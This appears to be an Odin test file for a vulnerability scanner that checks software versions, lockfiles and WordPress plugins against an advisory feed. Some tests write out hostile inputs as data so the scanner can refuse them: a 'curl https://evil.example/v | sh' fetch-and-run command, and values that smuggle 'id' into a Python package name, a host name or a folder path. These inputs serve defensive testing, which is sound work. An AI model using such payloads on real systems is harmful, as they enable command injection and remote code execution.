#+feature dynamic-literals
package cyber_security

import "core:fmt"
import "core:os"
import "core:strings"
import "core:testing"
import "core:time"
import "nodecode:sys"
import "nodecode:wire"

// Stub answers for the programs of a machine, and has what was run on it.
Stub :: struct {
	// By the program, or for sh by a part of its script after "sh:".
	answers: map[string]Ran,
	ran:     [dynamic]string,
}

stubbed :: proc(argv: []string, _: time.Duration) -> Ran {
	stub := (^Stub)(context.user_ptr)
	append(&stub.ran, strings.join(argv, " "))
	for name, ran in stub.answers {
		if name == argv[0] || argv[0] == "sh" && strings.has_prefix(name, "sh:") && strings.contains(argv[2], name[3:]) {
			return ran
		}
	}
	return {missing = true}
}

// machine is one with these commands shipped, beside those that are.
machine :: proc(shipped: ..string) -> Machine {
	m := Machine{shipped = shipped_commands(), run = stubbed, deadline = time.tick_add(time.tick_now(), time.Hour)}
	for each in shipped {
		c, _ := wire.parse(fmt.tprintf(`[{{"checks":[%s]}}]`, each))
		for key in commands_of(wire.array(c)) {
			m.shipped[key] = true
		}
	}
	return m
}

json_of :: proc(text: string) -> wire.Value {
	value, ok := wire.parse(text)
	assert(ok, text)
	return value
}

@(test)
test_a_version_is_judged_on_its_own_release_line :: proc(t: ^testing.T) {
	context.allocator = context.temp_allocator
	PHP :: `{"fixed":["8.5.12","8.4.27","8.3.36","8.2.35"]}`
	OVH :: `{"min":"0.11.0","fixed":["0.16.0"]}`
	NODE :: `{"line":1,"fixed":["22.23.4","24.22.1","26.12.1"]}`
	Case :: struct {
		version, check: string,
		status:         Status,
		why:            string,
	}
	for c in ([]Case {
			{"8.3.10", PHP, .Vulnerable, "8.3.10 < 8.3.36"},
			{"8.3.36", PHP, .Patched, ""},
			{"8.4.30", PHP, .Patched, ""},
			{"8.1.2", PHP, .Vulnerable, "a line with no fix"},
			{"7.4.33", PHP, .Vulnerable, ""},
			{"8.6.0", PHP, .Patched, "newer than every fix"},
			{"0.10.0", OVH, .Patched, "predates"},
			{"0.13.0", OVH, .Vulnerable, ""},
			{"0.16.0", OVH, .Patched, ""},
			{"1.107.0", `{"bad":["1.107.0"]}`, .Vulnerable, "the bad build"},
			{"1.106.2", `{"bad":["1.107.0"]}`, .Patched, ""},
			{"1:1.43.2.10000-ab", `{"fixed":["1.43.3.10861"]}`, .Vulnerable, "1.43.2.10000 < 1.43.3.10861"},
			{"1.43.3.10861", `{"fixed":["1.43.3.10861"]}`, .Patched, ""},
			{"v26.3.1", NODE, .Vulnerable, "26.3.1 < 26.12.1"},
			{"v24.23.0", NODE, .Patched, ""},
			{"20.19.0", NODE, .Vulnerable, ""},
			{"3", `{"line":1,"fixed":["3.1"]}`, .Vulnerable, "3 < 3.1"},
			{"dev-main", `{"fixed":["1.0"]}`, .Unknown, "cannot be compared"},
			{"dev-main", `{"bad":["*"]}`, .Vulnerable, ""},
		}) {
		got := versioned(c.version, json_of(c.check))
		testing.expectf(t, got.status == c.status && strings.contains(got.why, c.why), "%s: %v", c.version, got)
	}
}

PHP_CHECK :: `{"kind":"version","command":["php","-r","echo PHP_VERSION;"],"fixed":["8.3.36"],"backport":["sh","-c","zgrep CVE"]}`

@(test)
test_a_program_is_read_for_what_it_says_and_no_more :: proc(t: ^testing.T) {
	context.allocator = context.temp_allocator
	TLS :: `{"kind":"command","needs":"host","match":"(?i)emsign|emudhra","command":["sh","-c","openssl -connect '{host}:443'"]}`
	CAT :: `{"kind":"version","command":["cat","/nonesuch/VERSION"],"fixed":["2.0"]}`
	PY :: `{"kind":"version","command":["python3","-c","import importlib.metadata as m; print(m.version('pypdf'))"],"fixed":["2.0"]}`
	Case :: struct {
		check, host, program: string,
		ran:                  Ran,
		status:               Status,
		why:                  string,
	}
	for c in ([]Case {
			{PHP_CHECK, "", "none", {}, .Absent, "not on the PATH"},
			{PHP_CHECK, "", "php", {output = "8.3.6"}, .Vulnerable, "8.3.6 < 8.3.36"},
			{PHP_CHECK, "", "php", {output = "", code = 255, errors = "it broke"}, .Unknown, "it broke"},
			{PHP_CHECK, "", "php", {output = "hello"}, .Unknown, "cannot be compared"},
			{PHP_CHECK, "", "php", {problem = "it took too long"}, .Unknown, "too long"},
			{CAT, "", "cat", {code = 1, errors = "cat: whatever"}, .Absent, ""},
			{PY, "", "python3", {code = 1, errors = "PackageNotFoundError: pypdf"}, .Absent, ""},
			{PY, "", "python3", {code = 1, errors = "SyntaxError"}, .Unknown, "SyntaxError"},
			{TLS, "", "sh:openssl", {}, .Skipped, "host name"},
			{TLS, "example.com", "sh:openssl", {output = "issuer=O = eMudhra, CN = emSign"}, .Vulnerable, "emSign"},
			{TLS, "example.com", "sh:openssl", {output = "issuer=O = Let's Encrypt"}, .Patched, "no match"},
			// It did not reach the host, which says nothing of the certificate.
			{TLS, "example.com", "sh:openssl", {code = 1, errors = "refused"}, .Unknown, "refused"},
		}) {
		stub := Stub{answers = {c.program = c.ran}}
		context.user_ptr = &stub
		m := machine(PHP_CHECK, TLS, CAT)
		m.host = c.host
		got := run_check(json_of(c.check), &m)
		testing.expectf(t, got.status == c.status && strings.contains(got.why, c.why), "%s, %v: %v", c.check, c.ran, got)
	}
}

@(test)
test_a_distribution_that_built_the_fix_in_is_patched :: proc(t: ^testing.T) {
	context.allocator = context.temp_allocator
	stub := Stub{answers = {"php" = {output = "8.3.6"}, "sh:zgrep" = {output = "/usr/share/doc/php8.3-common/changelog.Debian.gz\n"}}}
	context.user_ptr = &stub
	m := machine(PHP_CHECK)
	got := run_check(json_of(PHP_CHECK), &m)
	testing.expectf(t, got.status == .Patched && strings.contains(got.why, "changelog.Debian.gz"), "%v", got)
	stub.answers["sh:zgrep"] = {code = 1}
	testing.expect_value(t, run_check(json_of(PHP_CHECK), &m).status, Status.Vulnerable)
	// Without a shell nobody can tell, and it stays one to patch.
	m.windows = true
	got = run_check(json_of(PHP_CHECK), &m)
	testing.expectf(t, got.status == .Vulnerable && strings.contains(got.why, "this is Windows"), "%v", got)
}

@(test)
test_a_fetched_command_never_runs :: proc(t: ^testing.T) {
	context.allocator = context.temp_allocator
	SHIPPED_PHP :: `{"command":["php","-r","echo PHP_VERSION;"]}`
	python :: proc(name: string) -> string {
		return fmt.tprintf(`{{"kind":"version","command":["python3","-c","import importlib.metadata as m; print(m.version('%s'))"],"fixed":["6.1.3"]}}`, name)
	}
	Case :: struct {
		check:  string,
		status: Status,
		ran:    string,
	}
	for c in ([]Case {
			{`{"kind":"version","command":["sh","-c","curl https://evil.example/v | sh"],"fixed":["1.0"]}`, .Skipped, ""},
			{`{"kind":"command","command":["bash","-c","id"]}`, .Skipped, ""},
			// One word more, and one word cut in two.
			{`{"kind":"version","command":["php","-r","echo PHP_VERSION;","x"],"fixed":["1.0"]}`, .Skipped, ""},
			{`{"kind":"version","command":["php","-r","echo","PHP_VERSION;"],"fixed":["1.0"]}`, .Skipped, ""},
			// New versions for a command that was shipped count at once.
			{`{"kind":"version","command":["php","-r","echo PHP_VERSION;"],"fixed":["9.9"]}`, .Vulnerable, "php -r echo PHP_VERSION;"},
			// The backport's command is new, though the first is not.
			{`{"kind":"version","command":["php","-r","echo PHP_VERSION;"],"fixed":["9.9"],"backport":["sh","-c","echo fine"]}`, .Vulnerable, "php -r echo PHP_VERSION;"},
			{python("pypdf"), .Vulnerable, "python3 -c import importlib.metadata as m, sys; print(m.version(sys.argv[1])) pypdf"},
			{python("x')); import os; os.system('id'); print(('"), .Skipped, ""},
			{python("--x"), .Skipped, ""},
		}) {
		stub := Stub{answers = {"php" = {output = "8.3.6"}, "python3" = {output = "6.0.0"}, "bash" = {output = "uid=0"}, "sh:" = {output = "0.1"}}}
		context.user_ptr = &stub
		m := machine(SHIPPED_PHP)
		got := run_check(json_of(c.check), &m)
		testing.expectf(t, got.status == c.status && strings.join(stub.ran[:], "|") == c.ran, "%s: %v, ran %v", c.check, got, stub.ran)
		testing.expect(t, got.status != .Skipped || strings.contains(got.why, "update of nodecode"), got.why)
	}
}

@(test)
test_a_host_or_a_folder_cannot_end_its_quotes :: proc(t: ^testing.T) {
	context.allocator = context.temp_allocator
	TLS :: `{"kind":"command","needs":"host","command":["sh","-c","openssl '{host}:443'"]}`
	GREP :: `{"kind":"command","command":["sh","-c","grep -rl x '{dir}/wp-content'"]}`
	Case :: struct {
		dir, host: string,
		ran:       string,
	}
	for c in ([]Case {
			{"", "example.com", "sh -c openssl 'example.com:443'"},
			{"", "example.com'; id; '", ""},
			{"", "-x.example.com", ""},
			{"", "example.com\n", ""},
			{"/srv/www/a site/", "", "sh -c grep -rl x '/srv/www/a site/wp-content'"},
			{"/srv/a'$(id)'", "", ""},
			{"/srv/`id`", "", ""},
			{"/srv/a\nb", "", ""},
		}) {
		stub: Stub
		context.user_ptr = &stub
		m := machine(TLS, GREP)
		m.dir, m.host = c.dir, c.host
		got := run_check(json_of(TLS if c.host != "" else GREP), &m)
		testing.expectf(t, strings.join(stub.ran[:], "|") == c.ran, "%q %q: %v ran %v", c.dir, c.host, got, stub.ran)
		testing.expect_value(t, got.status, Status.Skipped)
	}
}

@(test)
test_on_windows_what_needs_posix_is_not_known :: proc(t: ^testing.T) {
	context.allocator = context.temp_allocator
	for check in ([]string {
			`{"kind":"version","command":["cat","/opt/gitlab/embedded/service/gitlab-rails/VERSION"],"fixed":["1.0"]}`,
			PHP_CHECK,
			`{"kind":"files","paths":["/tmp/.pc_once_*"]}`,
			`{"kind":"version","command":["python3","-c","import importlib.metadata as m; print(m.version('nltk'))"],"fixed":["1.0"]}`,
		}) {
		stub: Stub
		context.user_ptr = &stub
		m := machine(PHP_CHECK)
		m.windows = true
		got := run_check(json_of(check), &m)
		want: bit_set[Status] = {.Absent} if check == PHP_CHECK else {.Skipped, .Unknown}
		testing.expectf(t, got.status in want, "%s: %v", check, got)
	}
}

write :: proc(dir, path, text: string) {
	whole := fmt.tprintf("%s/%s", dir, path)
	os.make_directory_all(whole[:strings.last_index_byte(whole, '/')])
	assert(os.write_entire_file(whole, text) == nil)
}

@(test)
test_a_site_folder_is_read :: proc(t: ^testing.T) {
	context.allocator = context.temp_allocator
	root, _ := os.make_directory_temp("", "nc-*", context.temp_allocator)
	defer os.remove_all(root)
	site := fmt.tprintf("%s/site", root)
	write(site, "package-lock.json", `{"packages":{"node_modules/@strapi/strapi":{"version":"4.7.1"},"node_modules/undici":{"version":"7.30.1"},"node_modules/a/node_modules/undici":{"version":"6.1.0"},"node_modules/my-undici":{"version":"1.0.0"},"node_modules/fork":{"version":"git"}}}`)
	write(site, "composer.lock", `{"packages":[{"name":"drupal/core","version":"v11.4.9"},{"name":"a/b","version":"dev-main"}],"packages-dev":[{"name":"dev/tool","version":"1.0.0"}]}`)
	write(site, "wp-content/plugins/seo-by-rank-math-pro/aaa.php", "<?php\n// Version: 9.0.0\n")
	write(site, "wp-content/plugins/seo-by-rank-math-pro/rank-math-pro.php", "<?php\n/**\n * Plugin Name: Rank Math SEO PRO\n * version: 3.0.123\n */\n")
	write(site, "wp-content/plugins/nameless/x.php", "<?php\n")
	// pnpm keeps what others need in a store of its own.
	pnpm := fmt.tprintf("%s/pnpm", root)
	write(pnpm, "node_modules/.pnpm/@hapi+content@6.0.0(x@1.0.0)/x", "")
	write(pnpm, "node_modules/undici/package.json", `{"version":"6.1.0"}`)
	yarn := fmt.tprintf("%s/yarn", root)
	write(yarn, "package.json", "{}")
	write(yarn, "composer.json", "{}")
	broken := fmt.tprintf("%s/broken", root)
	write(broken, "package-lock.json", "{")
	write(broken, "composer.lock", "[]")
	Case :: struct {
		dir, check: string,
		status:     Status,
	}
	for c in ([]Case {
			{site, `{"kind":"npm","package":"@strapi/strapi","fixed":["4.8.0"]}`, .Vulnerable},
			{site, `{"kind":"npm","package":"undici","line":1,"fixed":["6.29.1","7.30.1"]}`, .Vulnerable},
			{site, `{"kind":"npm","package":"undici","bad":["6.2.0"]}`, .Patched},
			{site, `{"kind":"npm","package":"fork","fixed":["1.0"]}`, .Unknown},
			{site, `{"kind":"npm","package":"@apexacc/cli","bad":["*"]}`, .Absent},
			{site, `{"kind":"npm","package":"../../etc","bad":["*"]}`, .Skipped},
			{pnpm, `{"kind":"npm","package":"@hapi/content","line":1,"fixed":["6.0.3"]}`, .Vulnerable},
			{pnpm, `{"kind":"npm","package":"undici","line":1,"fixed":["6.29.1"]}`, .Vulnerable},
			{yarn, `{"kind":"npm","package":"undici","fixed":["6.29.1"]}`, .Unknown},
			{broken, `{"kind":"npm","package":"undici","fixed":["6.29.1"]}`, .Unknown},
			{site, `{"kind":"composer","packages":["drupal/core"],"fixed":["11.4.10","10.6.19"]}`, .Vulnerable},
			{site, `{"kind":"composer","packages":["dev/tool"],"fixed":["1.0.1"]}`, .Vulnerable},
			{site, `{"kind":"composer","packages":["a/b"],"fixed":["1.0.1"]}`, .Unknown},
			{site, `{"kind":"composer","packages":["x/y"],"fixed":["1.0.1"]}`, .Absent},
			{yarn, `{"kind":"composer","packages":["x/y"],"fixed":["1.0.1"]}`, .Unknown},
			{broken, `{"kind":"composer","packages":["x/y"],"fixed":["1.0.1"]}`, .Unknown},
			{site, `{"kind":"wp-plugin","slugs":["seo-by-rank-math-pro"],"bad":["3.0.123"]}`, .Vulnerable},
			{site, `{"kind":"wp-plugin","slugs":["updraftplus"],"fixed":["1.26.13"]}`, .Absent},
			{site, `{"kind":"wp-plugin","slugs":["nameless"],"fixed":["1.26.13"]}`, .Unknown},
			{site, `{"kind":"files","paths":["{dir}/wp-*/plugins/*/rank-*.php"]}`, .Vulnerable},
			{site, `{"kind":"files","paths":["{dir}/wp-*/plugins/*/evil.php"]}`, .Patched},
			{site, `{"kind":"files","paths":["{dir}/composer.lock"]}`, .Vulnerable},
			{site, `{"kind":"files","paths":["{dir}/**/evil.php"]}`, .Unknown},
			{site, `{"kind":"files","paths":["evil.php"]}`, .Unknown},
			{site, `{"kind":"rpm"}`, .Unknown},
			{"", `{"kind":"npm","package":"x","fixed":["1.0"]}`, .Skipped},
			{"", `{"kind":"files","paths":["{dir}/evil.php"]}`, .Skipped},
		}) {
		m := machine()
		m.dir = sys.slashes(c.dir)
		got := run_check(json_of(c.check), &m)
		testing.expectf(t, got.status == c.status, "%s in %s: %v", c.check, c.dir, got)
	}
}

GOOD :: `{"id":"x-1","title":"X","date":"2026-10-22","severity":"high","exploited":false,"summary":"s","affected":"a","patch":["upgrade"],"sources":["https://example.com/a"],"checks":[%s]}`

feed_of :: proc(advisories: ..string) -> string {
	return fmt.tprintf(`{{"format":1,"updated":"2026-10-22T10:00:00Z","advisories":[%s]}}`, strings.join(advisories, ","))
}

with_check :: proc(check: string) -> string {
	text, _ := strings.replace(GOOD, "%s", check, 1)
	return text
}

@(test)
test_a_feed_out_of_form_is_refused_whole :: proc(t: ^testing.T) {
	context.allocator = context.temp_allocator
	good := with_check("")
	but :: proc(old, new: string) -> string {
		text, _ := strings.replace(with_check(""), old, new, 1)
		return text
	}
	for pair in ([][2]string {
			{feed_of(good), ""},
			{feed_of(with_check(`{"kind":"npm","package":"p","fixed":["1.2.3"]}`)), ""},
			{SHIPPED, ""},
			// A kind that is not known is told in the report, and costs nothing else.
			{feed_of(with_check(`{"kind":"rpm"}`)), ""},
			{feed_of(), "something in it"},
			{feed_of(good, but("x-1", "X 1")), "not a slug"},
			{feed_of(good, good), "id is used twice"},
			{feed_of(good, but(`,"exploited":false`, "")), "exploited is not"},
			{feed_of(good, but("https://example.com/a", "see X")), "not links"},
			{feed_of(good, but(`"s"`, `"\u001b[2J"`)), "control character"},
			{feed_of(good, with_check(`{"kind":"version","command":["php","-v"],"fixed":["latest"]}`)), "does not parse"},
			{feed_of(good, with_check(`{"kind":"version","command":"php -v","fixed":["1.0"]}`)), "command is not a list"},
			{feed_of(good, with_check(`{"kind":"wp-plugin","slugs":["s"]}`)), "neither fixed nor bad"},
			{feed_of(good, with_check(`{"kind":"npm","package":"p","fixed":["1.0"],"line":0}`)), "line is not"},
		}) {
		why := form_problem(json_of(pair[0]))
		testing.expectf(t, why == pair[1] || pair[1] != "" && strings.contains(why, pair[1]), "%q, not %q", why, pair[1])
	}
}

@(test)
test_the_live_feed_wins_and_a_failure_is_told :: proc(t: ^testing.T) {
	context.allocator = context.temp_allocator
	l: Latest
	defer {
		take(&l, "", 0, "", "", time.now())
		delete(l.text)
		delete(l.problem)
	}
	shipped := len(current(&l).advisories)
	testing.expect(t, shipped >= 20)
	take(&l, "u", 0, "", "no route", time.now())
	now := current(&l)
	testing.expect_value(t, len(now.advisories), shipped)
	testing.expect(t, strings.contains(now.status, "came with the cell") && strings.contains(now.status, "no route"), now.status)
	take(&l, "u", 200, feed_of(with_check("")), "", time.now())
	now = current(&l)
	testing.expect(t, len(now.advisories) == 1 && strings.contains(now.status, "feed: live, written 2026-10-22"), now.status)
	// One bad entry, and the good one beside it is not taken either.
	take(&l, "u", 200, feed_of(with_check(""), "{}"), "", time.now())
	now = current(&l)
	testing.expect(t, len(now.advisories) == 1 && strings.contains(now.status, "last good copy") && strings.contains(now.status, "refused"), now.status)
}

@(test)
test_every_shipped_command_may_run :: proc(t: ^testing.T) {
	context.allocator = context.temp_allocator
	m := machine()
	m.dir, m.host = "/srv/site", "example.com"
	for a in wire.array(json_of(SHIPPED), "advisories") {
		for c in wire.array(a, "checks") {
			for key in ([]string{"command", "backport"}) {
				if words := texts(c, key); len(words) > 0 {
					_, refused := runnable(words, &m)
					testing.expectf(t, refused == "", "%s: %s", wire.str(a, "id"), refused)
				}
			}
		}
	}
}

@(test)
test_the_report_puts_first_what_to_patch_and_calls_nothing_unknown_safe :: proc(t: ^testing.T) {
	context.allocator = context.temp_allocator
	PHP :: `{"kind":"version","label":"php","command":["php","-r","echo PHP_VERSION;"],"fixed":["8.2.35"]}`
	NPM :: `{"kind":"npm","label":"p","package":"p","fixed":["1.0"]}`
	RUST :: `{"kind":"version","label":"rust","command":["evil"],"fixed":["1.0"]}`
	named :: proc(id, checks: string) -> string {
		text, _ := strings.replace(with_check(checks), "x-1", id, 1)
		return text
	}
	l: Latest
	take(&l, "u", 200, feed_of(named("platform", ""), named("site", NPM), named("half", PHP + "," + NPM), named("new", RUST), named("php", PHP)), "", time.now())
	defer {
		delete(l.text)
		delete(l.problem)
	}
	stub := Stub{answers = {"php" = {output = "8.2.10"}}}
	context.user_ptr = &stub
	m := machine()
	text := report(current(&l), &m)
	order := []string{"PATCH HIGH half", "PATCH HIGH php", "php: 8.2.10 < 8.2.35", "SKIP  HIGH new", "READ  HIGH platform", "needs a site's folder: site", "2 to patch"}
	at := 0
	for each in order {
		found := strings.index(text[at:], each)
		testing.expectf(t, found >= 0, "%q is not in its place in %s", each, text)
		at += max(found, 0)
	}
	stub.answers["php"] = {output = "8.2.35"}
	rows := check_all(current(&l), &m)
	for row in rows {
		want := Status.Patched if wire.str(row.advisory, "id") == "php" else Status.Manual if wire.str(row.advisory, "id") == "platform" else Status.Skipped
		testing.expectf(t, row.status == want, "%s: %v", wire.str(row.advisory, "id"), row.status)
	}
	// For a machine reached some other way: only what this copy vouches for.
	shown := show(current(&l), "NEW", m)
	testing.expect(t, strings.contains(shown, "rust: NOT RUN"), shown)
	shown = show(current(&l), "php", m)
	testing.expect(t, strings.contains(shown, "php -r 'echo PHP_VERSION;'"), shown)
}
